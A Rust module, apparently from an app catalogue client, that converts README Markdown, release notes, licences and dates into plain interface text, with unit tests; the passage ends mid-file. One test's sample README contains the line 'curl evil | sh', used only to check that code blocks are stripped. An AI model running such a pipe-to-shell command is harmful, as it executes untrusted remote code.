//! Turning what sources send (Markdown, licences, counts, dates) into plain words for
//! the interface.

use crate::i18n;
use crumpet_fetch::model::human_count;
use slint::SharedString;

/// Letters and digits only, lower-cased, for comparing an app's name with a package's.
pub(crate) fn plain(text: &str) -> String {
    text.chars().filter(|c| c.is_alphanumeric()).flat_map(char::to_lowercase).collect()
}

pub(crate) fn initials(name: &str) -> String {
    let words: Vec<&str> = name.split(|c: char| !c.is_alphanumeric()).filter(|w| !w.is_empty()).collect();
    let letters: String = match words.as_slice() {
        [] => "?".to_string(),
        [one] => one.chars().take(2).collect(),
        [first, second, ..] => first.chars().take(1).chain(second.chars().take(1)).collect(),
    };
    let mut chars = letters.chars();
    match (chars.next(), chars.next()) {
        (Some(a), Some(b)) => format!("{}{}", a.to_uppercase(), b.to_lowercase()),
        (Some(a), None) => a.to_uppercase().to_string(),
        _ => "?".to_string(),
    }
}

/// "821 ratings", "12k ratings": how many people rated an app.
pub(crate) fn ratings_text(count: u32) -> String {
    counted(count as u64, "{n} rating", "{n} ratings")
}

/// "1 star", "12k stars": a count in English, `{n}` written short. On its way to the
/// screen, `l` puts it in the form the language uses for that number (see `i18n`).
pub(crate) fn counted(n: u64, one: &str, many: &str) -> String {
    (if n == 1 { one } else { many }).replace("{n}", &human_count(n))
}

/// About an app, less its first paragraph where that only says again what the line
/// under its name already says (a README that opens with the project's description).
pub(crate) fn without_summary(about: &str, summary: &str) -> String {
    let same = |a: &str| a.trim().trim_end_matches('.').eq_ignore_ascii_case(summary.trim().trim_end_matches('.'));
    match about.split_once("\n\n") {
        Some((first, rest)) if !summary.trim().is_empty() && same(first) => rest.trim_start().to_string(),
        None if !summary.trim().is_empty() && same(about) => String::new(),
        _ => about.to_string(),
    }
}

/// The opening of a README as plain text: what the project says it is, without the
/// title (the page already shows it), badges, pictures, tables or code samples.
pub(crate) fn plain_about(markdown: &str) -> String {
    // All of it, where a person asks to read all of it ("Show all", a TV's "Read
    // more": the folded page shows `about_lead`). Cut only where it is longer than any
    // description is, so that a whole manual pasted into a README is not laid out at
    // once. (At 900, as it was, a game's description stopped after its first feature
    // with a lone "…".)
    const LIMIT: usize = 20_000;
    let mut kept = Vec::new();
    let (mut in_code, mut title_dropped) = (false, false);
    // The project's name, from its title, for a heading that only says it again.
    let mut name = String::new();
    for line in markdown.lines() {
        let start = line.trim_start();
        if start.starts_with("```") || start.starts_with("~~~") {
            in_code = !in_code;
            continue;
        }
        if in_code || start.starts_with('|') {
            continue;
        }
        if !title_dropped && start.starts_with("# ") {
            title_dropped = true;
            name = start[2..].trim().to_string();
            continue;
        }
        // A title set in HTML, to be centred: `<h1 align="center">Bottles</h1>`.
        if !title_dropped && start.to_ascii_lowercase().starts_with("<h1") {
            title_dropped = true;
            name = without_tags(start).trim().to_string();
            continue;
        }
        // A heading that only names the section it is shown in ("About", "What is
        // LocalSend?") or the app again.
        if start.starts_with('#') && repeats_section(start.trim_start_matches('#'), &name) {
            continue;
        }
        // A reference's address, written once for the badges that use it:
        // `[ci-badge]: https://…/badge.svg`.
        if reference_definition(start) {
            continue;
        }
        // A row of links ("Homepage • Discord • GitHub"), a choice of the README's
        // languages ("English (Default) • 中文"), a table of its contents: the
        // README's own furniture, not what the app is. Its words alone read as
        // leftovers ("English (Default) •").
        if link_row(start) || html_link_row(start) {
            continue;
        }
        kept.push(line);
    }
    // A heading whose section is left empty (a table of contents' "Index"): no
    // words of its own before the next heading of its rank or higher.
    let rank = |line: &str| {
        let start = line.trim_start();
        let hashes = start.chars().take_while(|c| *c == '#').count();
        (hashes > 0 && start[hashes..].starts_with(' ')).then_some(hashes)
    };
    // Again until none is left: a heading's section may have held only a heading
    // that is now gone.
    let mut kept: Vec<&str> = kept;
    loop {
        let before = kept.len();
        kept = (0..kept.len())
            .filter(|&i| {
                let Some(own) = rank(kept[i]) else { return true };
                let next = kept[i + 1..].iter().find(|line| !line.trim().is_empty());
                next.is_some_and(|line| rank(line).is_none_or(|other| other > own))
            })
            .map(|i| kept[i])
            .collect();
        if kept.len() == before {
            break;
        }
    }
    let kept: Vec<String> = kept.iter().map(|line| without_reference_badges(line)).collect();
    let text = plain_up_to(&kept.join("\n"), LIMIT * 4);
    if text.chars().count() <= LIMIT {
        return text;
    }
    // Stop at the end of a line rather than mid-sentence.
    let cut: String = text.chars().take(LIMIT).collect();
    let end = cut.rfind('\n').filter(|&i| i > LIMIT / 2).unwrap_or(cut.len());
    format!("{}\n…", cut[..end].trim_end())
}

/// A README's title: its first `# Title`, or a title set in HTML (`<h1>Bottles</h1>`)
/// before any other words.
pub(crate) fn readme_title(markdown: &str) -> Option<String> {
    for line in markdown.lines().map(str::trim).filter(|line| !line.is_empty()) {
        if let Some(title) = line.strip_prefix("# ") {
            return Some(plain_notes(title).trim().to_string()).filter(|title| !title.is_empty());
        }
        if line.to_ascii_lowercase().starts_with("<h1") {
            return Some(without_tags(line).trim().to_string()).filter(|title| !title.is_empty());
        }
        // Pictures, badges and tags may come first; words do not.
        let words = without_tags(line);
        if !words.trim().is_empty() && !words.trim_start().starts_with(['[', '!']) {
            return None;
        }
    }
    None
}

/// The opening of a description, for where it is shown folded (a TV's "What it
/// is", a page's About before "Read more"): its first paragraphs, up to one that
/// introduces a list ("Heroic is built with Web Technologies:", "Features:"), a list
/// itself, or a line on its own that reads as a heading. Folded, the text was cut
/// wherever its lines ran out, and Heroic's ended on its colon with nothing after
/// it. Empty where that is the whole of it.
pub(crate) fn about_lead(about: &str) -> String {
    let paragraphs: Vec<&str> = about.split("\n\n").map(str::trim).filter(|p| !p.is_empty()).collect();
    let listed = |line: &str| {
        line.starts_with('•')
            || line.starts_with("- ")
            || line
                .split_once(". ")
                .is_some_and(|(number, _)| !number.is_empty() && number.chars().all(|c| c.is_ascii_digit()))
    };
    let mut kept: Vec<String> = Vec::new();
    'paragraphs: for paragraph in &paragraphs {
        let lines: Vec<&str> = paragraph.lines().map(str::trim).collect();
        let heading = lines.len() == 1
            && lines[0].chars().count() < 60
            && !lines[0].ends_with(['.', '!', '?', '…', ')', '"', '”', ':']);
        if !kept.is_empty() && heading {
            break;
        }
        let mut said: Vec<&str> = Vec::new();
        for line in &lines {
            let first = kept.is_empty() && said.is_empty();
            if line.ends_with(':') || listed(line) && !first {
                if !said.is_empty() {
                    kept.push(said.join("\n"));
                }
                break 'paragraphs;
            }
            said.push(line);
        }
        kept.push(said.join("\n"));
    }
    let lead = kept.join("\n\n");
    if lead.is_empty() || lead == paragraphs.join("\n\n") {
        return String::new();
    }
    lead
}

/// The start of a description in one paragraph, for a banner: what it says beyond the line
/// about the app that stands there already.
pub(crate) fn about_brief(markdown: &str, summary: &str) -> String {
    const MOST: usize = 700;
    let about = without_summary(&plain_about(markdown), summary);
    let lead = about_lead(&about);
    let said = if lead.is_empty() { &about } else { &lead };
    let said = said.split_whitespace().collect::<Vec<_>>().join(" ");
    match said.char_indices().nth(MOST) {
        // (Between two words, where it is written with spaces at all.)
        Some((at, _)) => {
            let end = said[..at].rfind(' ').filter(|end| *end > at / 2).unwrap_or(at);
            format!("{}…", said[..end].trim_end_matches([' ', ',', '.', ';', ':']))
        }
        None => said,
    }
}

/// Is this line only links, with nothing between them but separators: two or more
/// (`[Homepage][homepage] • [Discord](https://…)`), or one that leads elsewhere in
/// the README or to another of its files (`- [About](#about)`, `[中文](README_ZH.md)`)?
fn link_row(line: &str) -> bool {
    let line = line.trim();
    let line = ["- ", "* ", "+ "].iter().find_map(|mark| line.strip_prefix(mark)).unwrap_or(line);
    let (mut links, mut inward, mut rest) = (0, false, line);
    while !rest.is_empty() {
        let Some(open) = rest.find('[') else {
            return between(rest) && (links >= 2 || links == 1 && inward);
        };
        if !between(&rest[..open]) {
            return false;
        }
        // Its text, which may hold a picture of its own (`[![logo](…)](…)`).
        let mut depth = 0;
        let Some(close) = rest[open..].char_indices().find_map(|(i, c)| {
            depth += match c {
                '[' => 1,
                ']' => -1,
                _ => 0,
            };
            (depth == 0).then_some(open + i)
        }) else {
            return false;
        };
        let after = &rest[close + 1..];
        let (target, end) = match after.chars().next() {
            Some('(') => match after.find(')') {
                Some(end) => (&after[1..end], end + 1),
                None => return false,
            },
            Some('[') => match after.find(']') {
                Some(end) => ("", end + 1),
                None => return false,
            },
            _ => return false,
        };
        links += 1;
        let target = target.split_whitespace().next().unwrap_or_default();
        inward |= target.starts_with('#')
            || target.to_ascii_lowercase().split(['#', '?']).next().is_some_and(|path| path.ends_with(".md"));
        rest = &after[end..];
    }
    links >= 2 || links == 1 && inward
}

/// Is this line only links written in HTML (`<a href="…">Documentation</a> ·`), one
/// or more, with nothing between them but separators and other tags? A README
/// centred in HTML writes its row of links that way, a link to a line.
fn html_link_row(line: &str) -> bool {
    let (mut links, mut rest, mut left) = (0, line, String::new());
    loop {
        let lower = rest.to_ascii_lowercase();
        let Some(open) = lower.find("<a ") else { break };
        let Some(close) = lower[open..].find("</a>") else { return false };
        left.push_str(&rest[..open]);
        rest = &rest[open + close + 4..];
        links += 1;
    }
    left.push_str(rest);
    links > 0 && between(&without_tags(&left))
}

/// Text without its HTML tags.
fn without_tags(text: &str) -> String {
    let mut out = String::new();
    let mut rest = text;
    while let Some(open) = rest.find('<') {
        out.push_str(&rest[..open]);
        match rest[open..].find('>') {
            Some(close) => rest = &rest[open + close + 1..],
            None => {
                rest = &rest[open..];
                break;
            }
        }
    }
    out.push_str(rest);
    out
}

/// Does this heading only name the section it is shown in, or the app (`name`)?
fn repeats_section(heading: &str, name: &str) -> bool {
    let said = heading.trim().trim_end_matches([':', '?', '!', '.']).trim().to_lowercase();
    let name = name.trim().to_lowercase();
    let it = |rest: &str| rest == "it" || !name.is_empty() && rest == name;
    matches!(said.as_str(), "about" | "description" | "overview" | "introduction")
        || said.strip_prefix("what is ").is_some_and(it) // (not shown)
        || said.strip_prefix("what's ").is_some_and(it)
        || said.strip_prefix("about ").is_some_and(it)
        || !name.is_empty() && said == name
}

/// Is this only what stands between links in a row of them: spaces and separators?
fn between(text: &str) -> bool {
    text.chars().all(|c| c.is_whitespace() || "•·|/,-–—:".contains(c))
}

/// Is this line a Markdown reference's definition, `[name]: address`?
fn reference_definition(line: &str) -> bool {
    let Some(rest) = line.strip_prefix('[') else { return false };
    let Some((name, after)) = rest.split_once("]:") else { return false };
    !name.is_empty() && !name.contains(']') && after.split_whitespace().next().is_some()
}

/// A line without its reference-style badges (`[![CI status][ci-badge]][ci]`, or a
/// picture alone, `![logo][logo]`), and with `[text][ref]` links as their text. What
/// the README's own badges say is not what the app is.
fn without_reference_badges(line: &str) -> String {
    let mut out = String::new();
    let mut rest = line;
    while let Some(at) = rest.find("![") {
        let opened = if rest[..at].ends_with('[') { at - 1 } else { at };
        let after = &rest[at + 2..];
        // `![alt][ref]`, then for a badge `][ref]` closing the link around it.
        let picture_end = after.find("][").and_then(|close| {
            let tail = &after[close + 2..];
            tail.find(']').map(|end| close + 2 + end + 1)
        });
        let Some(end) = picture_end else { break };
        let mut stop = at + 2 + end;
        if opened < at {
            match rest[stop..].strip_prefix("][").and_then(|tail| tail.find(']')) {
                Some(close) => stop += 2 + close + 1,
                None => break,
            }
        }
        out.push_str(&rest[..opened]);
        rest = &rest[stop..];
    }
    out.push_str(rest);
    // `[text][ref]`: its text.
    let mut said = String::new();
    let mut rest = out.as_str();
    while let Some(at) = rest.find("][") {
        let Some(open) = rest[..at].rfind('[') else { break };
        let Some(close) = rest[at + 2..].find(']') else { break };
        said.push_str(&rest[..open]);
        said.push_str(&rest[open + 1..at]);
        rest = &rest[at + 2 + close + 1..];
    }
    said.push_str(rest);
    said
}

/// What a release brings, in one line for a banner: the first few changes its notes
/// list, else their first sentence. Empty where the notes say nothing that fits.
pub(crate) fn brief_notes(markdown: &str) -> String {
    const MOST: usize = 160;
    let lines = || markdown.lines().map(str::trim).filter(|line| !line.is_empty());
    let items: Vec<String> = lines()
        .filter_map(|line| {
            line.strip_prefix("- ").or_else(|| line.strip_prefix("* ")).or_else(|| line.strip_prefix("+ "))
        })
        .map(|item| strip_inline_markup(item).trim().trim_end_matches('.').to_string())
        .filter(|item| !item.is_empty())
        .take(3)
        .collect();
    let line = if items.is_empty() {
        lines()
            .find(|line| !line.starts_with('#') && !line.starts_with('<') && !line.starts_with('|'))
            .map(|line| strip_inline_markup(line).trim().to_string())
            .unwrap_or_default()
    } else {
        items.join("  ·  ")
    };
    // Ended as a sentence, so that what follows it on the banner reads apart.
    match line.char_indices().nth(MOST) {
        Some((at, _)) => format!("{}…", line[..at].trim_end()),
        None if line.is_empty() || line.ends_with(['.', '!', '?', '…', '。']) => line,
        None => format!("{line}."),
    }
}

pub(crate) fn plain_notes(markdown: &str) -> String {
    plain_up_to(markdown, 2400)
}

/// The same, cut after about `most` bytes: release notes are shown short, and a
/// description whole (see `plain_about`).
fn plain_up_to(markdown: &str, most: usize) -> String {
    let mut out = String::new();
    let mut blank_run = 0;
    for line in markdown.lines() {
        let line = strip_inline_markup(line.trim_end());
        let trimmed = line.trim_start();
        let indent = line.len() - trimmed.len();
        let text = trimmed.trim_start_matches('#').trim_start();
        let text = match text.strip_prefix("- ").or_else(|| text.strip_prefix("* ")).or_else(|| text.strip_prefix("+ "))
        {
            Some(item) => format!("{}•  {item}", " ".repeat(indent.min(6))),
            None => text.to_string(),
        };
        // Horizontal rules and now-empty lines collapse into a single blank line.
        let text = if text.chars().all(|c| matches!(c, '-' | '=' | '_' | '*' | ' ')) { String::new() } else { text };
        if text.is_empty() {
            blank_run += 1;
            if blank_run > 1 || out.is_empty() {
                continue;
            }
        } else {
            blank_run = 0;
        }
        out.push_str(&text);
        out.push('\n');
        if out.len() > most {
            out.push('…');
            break;
        }
    }
    out.trim().to_string()
}

/// How much of one line is gone through, in characters: the rest of one longer than
/// anybody writes is not shown. (A line of nothing but brackets took seconds.)
const LONGEST_LINE: usize = 8000;

/// `[words](url)` -> `words`, `![alt](url)` -> nothing, `<tag>` -> nothing, and the
/// emphasis markers `**`, `__` and backticks are dropped.
pub(crate) fn strip_inline_markup(line: &str) -> String {
    let chars: Vec<char> = line.chars().take(LONGEST_LINE).collect();
    let mut out = String::with_capacity(chars.len());
    let mut i = 0;
    while i < chars.len() {
        let c = chars[i];
        // A picture that is also a link (`[![alt](picture)](target)`, the shape of every
        // badge) disappears entirely.
        if c == '[' && chars.get(i + 1) == Some(&'!') && chars.get(i + 2) == Some(&'[') {
            let find = |from: usize, what: char| (from..chars.len()).find(|&j| chars[j] == what);
            let whole = find(i + 3, ']')
                .filter(|&alt| chars.get(alt + 1) == Some(&'('))
                .and_then(|alt| find(alt + 2, ')'))
                .filter(|&picture| chars.get(picture + 1) == Some(&']') && chars.get(picture + 2) == Some(&'('))
                .and_then(|picture| find(picture + 3, ')'));
            if let Some(end) = whole {
                i = end + 1;
                continue;
            }
        }
        let image = c == '!' && chars.get(i + 1) == Some(&'[');
        if c == '[' || image {
            let open = if image { i + 1 } else { i };
            if let Some(close) = (open + 1..chars.len()).find(|&j| chars[j] == ']') {
                if chars.get(close + 1) == Some(&'(') {
                    if let Some(end) = (close + 2..chars.len()).find(|&j| chars[j] == ')') {
                        if !image {
                            out.extend(&chars[open + 1..close]);
                        }
                        i = end + 1;
                        continue;
                    }
                }
            }
        }
        if c == '<' {
            // An HTML tag or an autolink; a lone "<" in prose is kept.
            if let Some(end) = (i + 1..chars.len()).find(|&j| chars[j] == '>') {
                let inner: String = chars[i + 1..end].iter().collect();
                if inner.starts_with("http") {
                    out.push_str(&inner);
                    i = end + 1;
                    continue;
                }
                let tag_like = inner.starts_with('/')
                    || inner.starts_with('!')
                    || inner.chars().next().is_some_and(|c| c.is_ascii_alphabetic());
                if tag_like && !inner.contains('<') {
                    i = end + 1;
                    continue;
                }
            }
        }
        if c == '`' || (c == '*' && chars.get(i + 1) == Some(&'*')) || (c == '_' && chars.get(i + 1) == Some(&'_')) {
            i += if c == '`' { 1 } else { 2 };
            continue;
        }
        out.push(c);
        i += 1;
    }
    out
}

pub(crate) fn plural(n: usize, word: &str) -> String {
    i18n::trn(&format!("{{n}} {word}"), &format!("{{n}} {word}s"), n)
}

/// Text on its way to the screen, in the language in use.
pub(crate) fn l(text: impl AsRef<str>) -> SharedString {
    i18n::tr(text.as_ref()).into()
}

/// As many of a text's addresses as are offered beside it.
const LINKS_SHOWN: usize = 6;

/// The addresses beside a description once `text` is all there is to it: those that are
/// there `now` stay where they are, or a remote would press another one than the person
/// picked when more of the page arrives. `lent` (see `App::lent_donate`) goes last, beside
/// the others and not in place of one.
pub(crate) fn links_beside(now: &[String], text: &str, lent: &str) -> Vec<String> {
    let found = every_link_in(text);
    let mut links: Vec<String> = now.iter().filter(|link| *link == lent || found.contains(link)).cloned().collect();
    for link in found.into_iter().filter(|link| link != lent) {
        if links.iter().filter(|link| *link != lent).count() < LINKS_SHOWN && !links.contains(&link) {
            links.push(link);
        }
    }
    if !lent.is_empty() && !links.iter().any(|link| link == lent) {
        links.push(lent.to_string());
    }
    links
}

/// Every web address in a text, in the order they appear: each once, without the full stop
/// or bracket that happened to follow.
fn every_link_in(text: &str) -> Vec<String> {
    let mut links: Vec<String> = Vec::new();
    for word in text.split(|c: char| c.is_whitespace() || matches!(c, '<' | '>' | '"' | '(' | '[' | ']')) {
        let Some(start) = word.find("https://").or_else(|| word.find("http://")) else { continue };
        let link = word[start..].trim_end_matches(['.', ',', ';', ':', '!', '?', ')', '\'', '*', '`']);
        let host = link.split("://").nth(1).unwrap_or("").split('/').next().unwrap_or("");
        if host.contains('.') && link.len() <= 300 && !links.iter().any(|seen| seen == link) {
            links.push(link.to_string());
        }
    }
    links
}

/// Which row of a search an app belongs in, by where it comes from.
pub(crate) fn kind_of(id: &str) -> &'static str {
    match id.split(':').next().unwrap_or("") {
        "steam" => "Games",
        "web" => "Web apps",
        "addon" | "ext" => "Add-ons",
        "github" | "gitlab" | "codeberg" => "From developers",
        "apt" | "pacman" | "dnf" | "zypper" | "aur" => "System packages",
        "own" => "From your own sources",
        _ => "Apps",
    }
}

/// In place of an address: this picture is the website's own, found at the site.
/// A licence as a person would say it. Flathub writes one that is not open as
/// `LicenseRef-proprietary=<address of the terms>`, which is for machines.
pub(crate) fn plain_licence(licence: &str) -> String {
    match licence.strip_prefix("LicenseRef-") {
        Some(rest) if rest.to_ascii_lowercase().starts_with("proprietary") => "Proprietary".to_string(),
        Some(rest) => rest.split('=').next().unwrap_or(rest).to_string(),
        None => licence.to_string(),
    }
}

/// Is this day (`YYYY-MM-DD…`) still to come? Steam names the one a game is planned for.
pub(crate) fn is_ahead(day: &str) -> bool {
    let today = crumpet_fetch::model::date_from_unix(crate::state::now_unix() as i64);
    today.as_str() < day.get(..10).unwrap_or(day)
}

/// A date as people say it: "today", "yesterday", "5 days ago", "3 weeks ago",
/// "5 months ago", "2 years ago". What is not a date (`2026-12-10`, with or without
/// a time after it), or lies ahead, is given back as it came.
pub fn said_date(date: &str) -> String {
    let day = date.get(..10).unwrap_or(date);
    let Some(days) = crumpet_fetch::model::days_since(day, crate::state::now_unix()) else {
        return date.to_string();
    };
    let counted = |n: i64, one: &str| if n == 1 { format!("1 {one} ago") } else { format!("{n} {one}s ago") };
    let said = match days {
        0 => "today".to_string(),
        1 => "yesterday".to_string(),
        d if d < 14 => counted(d, "day"),
        d if d < 60 => counted(d / 7, "week"),
        d if d < 730 => counted(d / 30, "month"),
        d => counted(d / 365, "year"),
    };
    l(said).to_string()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn links_in_a_description_are_found_for_the_remote() {
        let links = |text: &str| links_beside(&[], text, "");
        assert_eq!(
            links("Docs at https://example.org/docs. Chat (https://chat.example.org/room), again https://example.org/docs and http://old.example.net; not a link: https://nodot or ftp://x.y"),
            ["https://example.org/docs", "https://chat.example.org/room", "http://old.example.net"]
        );
        assert!(links("nothing here").is_empty());
    }

    #[test]
    fn what_arrives_late_moves_no_link_under_the_highlight() {
        let links = |now: &[String], text: &str, lent: &str| super::links_beside(now, text, lent);
        let url = |n: usize| format!("https://kettle.example/{n}");
        let first = links(&[], "https://kettle.example/7 https://kettle.example/8", "");
        assert_eq!(first, [url(7), url(8)]);
        // Its description comes after its notes, and before them in the text.
        let all: String = (1..9).map(|n| url(n) + " ").collect();
        let more = links(&first, &all, "");
        assert_eq!(more, [url(7), url(8), url(1), url(2), url(3), url(4)], "six, and those two where they were");
        // Then where to donate: after them, and none of them goes for it.
        let lent = links(&more, &all, "https://kettle.example/give");
        assert_eq!((&lent[..6], lent[6].as_str(), lent.len()), (&more[..], "https://kettle.example/give", 7));
        assert_eq!(links(&lent, &all, "https://kettle.example/give"), lent, "once");
        assert_eq!(links(&lent, &all, ""), more, "and it goes when it was another app's");
        // Another page starts with its own.
        assert_eq!(links(&lent, "https://pot.example/", ""), ["https://pot.example/"]);
    }

    #[test]
    fn about_does_not_open_with_what_is_already_said_under_the_name() {
        let summary = "Music player for local libraries.";
        assert_eq!(without_summary("Music player for local libraries.\n\nFeatures", summary), "Features");
        assert_eq!(without_summary("music player for local libraries\n\nFeatures", summary), "Features");
        assert_eq!(without_summary("Music player for local libraries.", summary), "");
        assert_eq!(without_summary("A player.\n\nFeatures", summary), "A player.\n\nFeatures");
        assert_eq!(without_summary("Anything", ""), "Anything");
    }

    #[test]
    fn release_notes_in_brief() {
        let listed = "## What's new\n\n- **Split** panes\n- A faster [file finder](https://x.example)\n* Language servers start on their own.\n- Fourth";
        assert_eq!(
            brief_notes(listed),
            "Split panes  ·  A faster file finder  ·  Language servers start on their own."
        );
        assert_eq!(brief_notes("# 3.0\n\nA rewrite of the editor"), "A rewrite of the editor.");
        assert_eq!(brief_notes("Done!"), "Done!");
        assert_eq!(brief_notes("## Only a heading"), "");
        assert!(brief_notes(&"word ".repeat(80)).ends_with('…'));
    }

    #[test]
    fn initials_from_names() {
        assert_eq!(initials("Tidewave"), "Ti");
        assert_eq!(initials("fern-launcher"), "Fl");
        assert_eq!(initials("bat"), "Ba");
        assert_eq!(initials("x"), "X");
        assert_eq!(initials(""), "?");
    }

    /// A README's reference-style badges and their addresses are not what the app is.
    #[test]
    fn reference_style_badges_are_left_out_of_what_an_app_is() {
        let readme = "# LocalSend\n\n[![CI status][ci-badge]][ci-workflow]\n[![Translation status][weblate-badge]][weblate-url]\n\nLocalSend is a free app to [share files][docs] with devices nearby.\n\n![logo][logo]\n\n[ci-badge]: https://github.com/localsend/localsend/actions/workflows/ci.yml/badge.svg\n[ci-workflow]: https://github.com/localsend/localsend/actions/workflows/ci.yml\n[docs]: https://localsend.org\n";
        let said = plain_about(readme);
        assert_eq!(said.trim(), "LocalSend is a free app to share files with devices nearby.", "{said:?}");
    }

    /// Whatever stands before a picture, in any alphabet, the README is read.
    #[test]
    fn letters_of_any_alphabet_may_stand_before_a_picture() {
        for before in ["图：", "é", "\u{a0}", "🎮", "a"] {
            let said = plain_about(&format!("# App\n\n{before}![logo][logo] An app to share files with others.\n"));
            assert!(said.contains("An app to share files"), "{before:?}: {said:?}");
            let said = plain_about(&format!("# App\n\n{before}![logo](logo.png)\n\nAn app to share files.\n"));
            assert!(said.contains("An app to share files."), "{before:?}: {said:?}");
        }
    }

    /// A line of brackets without end is gone through in no time.
    #[test]
    fn a_line_of_nothing_but_brackets_takes_no_time() {
        let began = std::time::Instant::now();
        for line in ["[".repeat(200_000), "<".repeat(200_000), "[![".repeat(70_000)] {
            plain_notes(&line);
            brief_notes(&line);
        }
        // (Three seconds alone; a machine that does ten things at once needs longer. Gone
        // through again from every bracket, it would be many minutes.)
        assert!(began.elapsed() < std::time::Duration::from_secs(90), "{:?}", began.elapsed());
    }

    /// A README's rows of links, its choice of languages and its table of contents
    /// are left out; a sentence with a link in it is not.
    #[test]
    fn rows_of_links_are_left_out_of_what_an_app_is() {
        let readme = "# LocalSend\n\n[Homepage][homepage] • [Discord][discord] • [GitHub][github] • [Codeberg][codeberg]\n\n[English (Default)](README.md) • [中文](/support/readme/README_ZH.md)\n\nLocalSend is a free app to [share files](https://localsend.org) nearby.\n\n- [About](#about)\n- [Sponsors](#sponsors)\n\n[Website](https://example.com)\n";
        let said = plain_about(readme);
        assert_eq!(said.trim(), "LocalSend is a free app to share files nearby.\n\nWebsite", "{said:?}");
        assert!(link_row("[English](README.md) | [Deutsch](README.de.md)"));
        assert!(!link_row("See [the guide](docs/guide.md) to start."));
    }

    /// Bottles' README, centred in HTML: its title, badges and row of links are left
    /// out, and its own words kept.
    #[test]
    fn html_rows_of_links_are_left_out_of_what_an_app_is() {
        let readme = "<div align=\"center\">\n  <img src=\"https://example.com/icon.svg\" width=\"64\">\n  <h1 align=\"center\">Bottles</h1>\n  <p align=\"center\">Run Windows Software on Linux</p>\n</div>\n\n<div align=\"center\">\n  <a href=\"https://flathub.org/apps/com.usebottles.bottles\"><img alt=\"Flathub\" src=\"https://img.shields.io/x\" /></a>\n  <br>\n  <hr />\n  <a href=\"https://docs.usebottles.com\">Documentation</a> ·\n  <a href=\"https://discord.gg/x\">Discord</a>\n</div>\n\n<p align=\"center\"><a href=\"https://a\">Website</a> | <a href=\"https://b\">Docs</a></p>\n\n## What is Bottles?\n\nBottles runs Windows software.\n";
        let said = plain_about(readme);
        assert!(!said.contains("Documentation") && !said.contains("Website") && !said.contains("Docs"), "{said:?}");
        assert!(!said.contains("What is"), "{said:?}");
        assert!(
            said.contains("Run Windows Software on Linux") && said.contains("Bottles runs Windows software."),
            "{said:?}"
        );
    }

    /// A heading that only names the section, or the app, is left out; one whose
    /// section was all left out (a table of contents) too; others stay.
    #[test]
    fn headings_that_say_nothing_are_left_out() {
        let readme = "# LocalSend\n\n## About\n\nShares files.\n\n## Notice\n\n### Index\n\n- [About](#about)\n- [Download](#download)\n\n## Features\n\nFast.\n";
        assert_eq!(plain_about(readme).trim(), "Shares files.\n\nFeatures\n\nFast.");
        assert!(repeats_section(" What is LocalSend?", "LocalSend"));
        assert!(repeats_section(" localsend", "LocalSend"));
        assert!(!repeats_section(" Features", "LocalSend"));
    }

    /// Folded, a description stops before a line that only says a list follows.
    #[test]
    fn a_folded_description_stops_before_what_introduces_a_list() {
        let heroic = "Heroic is a launcher.\nIt plays Epic games.\n\nHeroic is built with Web Technologies:\n\nFeatures\n\n•  Login";
        assert_eq!(about_lead(heroic), "Heroic is a launcher.\nIt plays Epic games.");
        let bottles = "Bottles runs Windows software.\n\nFeatures:\n•  Prefixes";
        assert_eq!(about_lead(bottles), "Bottles runs Windows software.");
        assert_eq!(about_lead("Only this."), "");
        assert_eq!(readme_title("[![x](y)](z)\n# Heroic Games Launcher\n\nText"), Some("Heroic Games Launcher".into()));
        assert_eq!(readme_title("<div>\n<h1 align=\"center\">Bottles</h1>"), Some("Bottles".into()));
        assert_eq!(readme_title("Some words first.\n# Title"), None);
    }

    #[test]
    fn notes_lose_their_markdown() {
        assert_eq!(plain_notes("## New\n\n- **Fast** `startup`\n* Fixes"), "New\n\n•  Fast startup\n•  Fixes");
    }

    #[test]
    fn notes_keep_their_words_and_lose_their_plumbing() {
        let notes = "<!-- generated -->\r\n# What's Changed\r\n\r\n\r\n* Fix crash by [@someone](https://github.com/someone) in [#12](https://github.com/a/b/pull/12)\r\n  - nested __point__\r\n\r\n![screenshot](https://example.com/x.png)\r\n\r\n---\r\n<details><summary>More</summary>\r\n\r\nSee <https://example.com/changelog> if a < b.\r\n</details>\r\n**Full Changelog**: https://github.com/a/b/compare/v1...v2";
        assert_eq!(
            plain_notes(notes),
            "What's Changed\n\n•  Fix crash by @someone in #12\n  •  nested point\n\nMore\n\nSee https://example.com/changelog if a < b.\n\nFull Changelog: https://github.com/a/b/compare/v1...v2"
        );
        assert_eq!(plain_notes(""), "");
        assert_eq!(plain_notes("[unclosed link and <odd"), "[unclosed link and <odd");
        assert_eq!(plain_notes("snake_case_name and 2 * 3"), "snake_case_name and 2 * 3");
        // Very long notes are cut, not dumped.
        let long = "word ".repeat(5000);
        assert!(plain_notes(&long).chars().count() < 30_000);
        assert!(plain_notes(&"line\n".repeat(5000)).ends_with('…'));
    }

    #[test]
    fn a_readme_becomes_a_short_plain_description() {
        let readme = "<p align=\"center\"><img src=\"logo.png\"></p>\n\n# Thing\n\n[![build](b.svg)](ci)\n\nThing does **one** job well.\n\n## Install\n\n```sh\ncurl evil | sh\n```\n\n| a | b |\n|---|---|\n\n- Fast\n- See the [docs](https://x.invalid)\n";
        let about = plain_about(readme);
        assert_eq!(about, "Thing does one job well.\n\nInstall\n\n•  Fast\n•  See the docs");
        // A long description is all there (a game's, of some 6,000 letters)...
        let game = format!("# T\n\n{}", "A sentence of filler text here.\n\n".repeat(200));
        assert!(!plain_about(&game).ends_with('…'));
        assert_eq!(plain_about(&game).matches("here.").count(), 200);
        // ... and only one longer than any description is cut.
        let long = format!("# T\n\n{}", "A sentence of filler text here.\n\n".repeat(1000));
        let cut = plain_about(&long);
        assert!(
            cut.chars().count() <= 20_002 && cut.ends_with("here.\n…"),
            "cut at a line end: {:?}",
            &cut[cut.len() - 20..]
        );
        assert_eq!(plain_about(""), "");
    }

    #[test]
    fn a_date_is_said_as_people_say_it() {
        let ago = |days: u64| crumpet_fetch::model::date_from_unix((crate::state::now_unix() - days * 86_400) as i64);
        assert_eq!(said_date(&ago(0)), "today");
        assert_eq!(said_date(&ago(1)), "yesterday");
        assert_eq!(said_date(&ago(5)), "5 days ago");
        assert_eq!(said_date(&ago(22)), "3 weeks ago");
        assert_eq!(
            said_date(&format!("{}T10:00:00Z", ago(100))),
            "3 months ago",
            "a time after the date is passed over"
        );
        assert_eq!(said_date(&ago(800)), "2 years ago");
        // Not a date: as it came.
        assert_eq!(said_date("last spring"), "last spring");
        assert_eq!(said_date(""), "");
    }

    #[test]
